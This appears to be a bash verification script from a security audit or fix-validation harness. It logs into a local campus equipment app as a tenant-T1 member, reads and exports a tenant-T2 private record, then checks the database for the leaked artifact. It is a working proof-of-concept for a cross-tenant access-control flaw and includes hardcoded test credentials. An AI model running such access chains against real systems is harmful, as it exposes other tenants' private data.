#!/usr/bin/env bash
# C1 - one end-to-end chain: a T1 member reads a T2 private record (F01) and then
# exports the same record through the background worker (F02). One session, one run.
set -euo pipefail
PORT="$1"; PHASE="$2"; PROJECT="$3"
BASE="http://127.0.0.1:${PORT}"
OUT="evidence/C1/${PHASE}"; mkdir -p "$OUT"
JAR="$(mktemp)"
EMAIL="member.t1@equipment.campusops.local"; PASS="CampusOps!A-EQ-MEM1-2026"
FOREIGN="A-ASSET-102"; FTENANT="A-EQ-T2"
TR="$OUT/trace.txt"

login=$(curl -s -c "$JAR" -X POST "$BASE/auth/login" -H "content-type: application/json" \
  -d "{\"email\":\"$EMAIL\",\"password\":\"$PASS\"}")
CSRF=$(printf '%s' "$login" | sed -n 's/.*"csrfToken":"\([^"]*\)".*/\1/p')

echo "# Step 1 (F01): same T1 session reads the T2 private record $FOREIGN" | tee "$TR"
curl -s -i -b "$JAR" -o "$OUT/step1-read.txt" "$BASE/api/equipment/assets/$FOREIGN"
head -1 "$OUT/step1-read.txt" | tee -a "$TR"

echo "# Step 2 (F02): the same session exports that record" | tee -a "$TR"
curl -s -i -b "$JAR" -X POST "$BASE/api/equipment/exports" \
  -H "content-type: application/json" -H "x-csrf-token: $CSRF" \
  -d "{\"recordId\":\"$FOREIGN\",\"tenantId\":\"$FTENANT\",\"format\":\"json\"}" \
  -o "$OUT/step2-export.txt"
head -1 "$OUT/step2-export.txt" | tee -a "$TR"

JOB=$(grep -oE '"(job_id|jobId)":"[^"]*"' "$OUT/step2-export.txt" | head -1 | sed -n 's/.*":"\([^"]*\)".*/\1/p' || true)
if [ -n "${JOB:-}" ]; then
  for i in $(seq 1 30); do
    st=$(curl -s -b "$JAR" "$BASE/api/equipment/exports/$JOB" | grep -oE '"status":"[^"]*"' | head -1 | sed -n 's/.*":"\([^"]*\)".*/\1/p')
    [ "$st" = "completed" ] && break; sleep 0.5
  done
  echo "# Step 3: stored artifact for the chain (owner, and does it hold $FOREIGN?)" | tee "$OUT/db.txt"
  docker compose -p "$PROJECT" exec -T postgres psql -XAtq -U campusops -d campusops -c \
    "SELECT artifact_id, owner_user_id, tenant_id, (content_text LIKE '%$FOREIGN%') AS leaks_foreign_record
     FROM artifacts WHERE artifact_id='ART-EXP-$JOB';" | tee -a "$OUT/db.txt"
else
  echo "# Chain stopped: no export job was created." | tee -a "$TR"
  echo "# DB readback: jobs and artifacts of A-EQ-T1-MEMBER that hold $FOREIGN" | tee "$OUT/db.txt"
  docker compose -p "$PROJECT" exec -T postgres psql -XAtq -U campusops -d campusops -c \
    "SELECT 'export_jobs_for_foreign_record', count(*) FROM async_jobs
       WHERE created_by_user_id='A-EQ-T1-MEMBER' AND payload::text LIKE '%$FOREIGN%'
     UNION ALL
     SELECT 'artifacts_with_foreign_record', count(*) FROM artifacts
       WHERE owner_user_id='A-EQ-T1-MEMBER' AND content_text LIKE '%$FOREIGN%';" | tee -a "$OUT/db.txt"
fi
rm -f "$JAR"; echo "---- saved to $OUT"
